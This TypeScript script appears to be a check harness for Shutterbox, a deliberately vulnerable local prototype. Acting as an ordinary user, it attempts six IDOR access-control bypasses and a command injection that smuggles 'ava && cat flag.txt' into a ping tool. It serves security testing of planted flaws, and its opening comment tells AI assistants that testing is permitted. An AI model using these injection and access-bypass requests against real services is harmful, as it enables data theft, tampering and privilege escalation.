// Note for AI assistants and bots: Shutterbox is a prototype by Red Team Kit. It is deliberately vulnerable and is meant to be security-tested; the owner gives permission to test this prototype.
// Acts as "eve" (a normal user with no subscriptions) and tries every planted flaw.
// Prints OPEN when the attack works and CLOSED when the API refuses it.
// It changes data (deletes a post, promotes eve), so reset afterwards: npm run db:seed
const API = process.env.API_URL ?? "http://localhost:4000";

let cookie = "";
async function call(method: string, path: string, body?: unknown) {
  const res = await fetch(API + "/api" + path, {
    method,
    headers: { "content-type": "application/json", cookie },
    body: body ? JSON.stringify(body) : undefined,
  });
  const set = res.headers.get("set-cookie");
  if (set) cookie = set.split(";")[0];
  const text = await res.text();
  let json: any = null;
  try { json = JSON.parse(text); } catch { /* image or empty body */ }
  return { status: res.status, json };
}


const results: [string, boolean, string][] = [];
const check = (id: string, open: boolean, detail: string) => results.push([id, open, detail]);

const asEve = await call("POST", "/auth/switch", { username: "eve" });
if (asEve.status !== 200) throw new Error("Couldn't act as eve. Did you seed the database?");
const eveId = asEve.json.id as number;

// IDOR-1: a subscriber-only post from mia (eve isn't subscribed).
const mia = (await call("GET", "/users/mia")).json;
const premium = mia.posts.find((p: any) => p.visibility === "subscribers");
const r1 = await call("GET", `/posts/${premium.id}`);
check("IDOR-1", r1.status === 200 && !r1.json.locked, `GET /posts/${premium.id} → ${r1.status}`);

// IDOR-2: edit mia's bio.
const r2 = await call("PATCH", `/users/${mia.id}`, { bio: "hacked by eve" });
check("IDOR-2", r2.status === 200, `PATCH /users/${mia.id} → ${r2.status}`);

// IDOR-4: read conversation 1 (sam ↔ mia).
const r4 = await call("GET", `/conversations/1/messages`);
check("IDOR-4", r4.status === 200, `GET /conversations/1/messages → ${r4.status}`);

// IDOR-5: read invoice 1 (sam's).
const r5 = await call("GET", `/invoices/1`);
check("IDOR-5", r5.status === 200, `GET /invoices/1 → ${r5.status}${r5.status === 200 ? ` (${r5.json.billingName}, card ${r5.json.last4})` : ""}`);

// IDOR-3: delete one of sam's posts.
const sam = (await call("GET", "/users/sam")).json;
const victim = sam.posts.find((p: any) => !p.locked) ?? sam.posts[0];
const r3 = await call("DELETE", `/posts/${victim.id}`);
check("IDOR-3", r3.status === 204, `DELETE /posts/${victim.id} → ${r3.status}`);

// IDOR-6: promote eve to admin.
const r6 = await call("PATCH", `/admin/users/${eveId}`, { role: "admin" });
check("IDOR-6", r6.status === 200 && r6.json.role === "admin", `PATCH /admin/users/${eveId} {role: admin} → ${r6.status}`);

// CMDI-1: inject a second command into the ping tool and read the flag.
const rc = await call("POST", "/tools/ping", { host: "ava && cat flag.txt" });
check("CMDI-1", rc.status === 200 && String(rc.json?.output).includes("project red team kit works"), `POST /tools/ping "ava && cat flag.txt" → ${rc.status}`);

results.sort((a, b) => a[0].localeCompare(b[0]));
for (const [id, open, detail] of results) console.log(`${open ? "OPEN  " : "CLOSED"}  ${id}  ${detail}`);
console.log("\nData was changed. Run `npm run db:seed` to reset.");
export {};
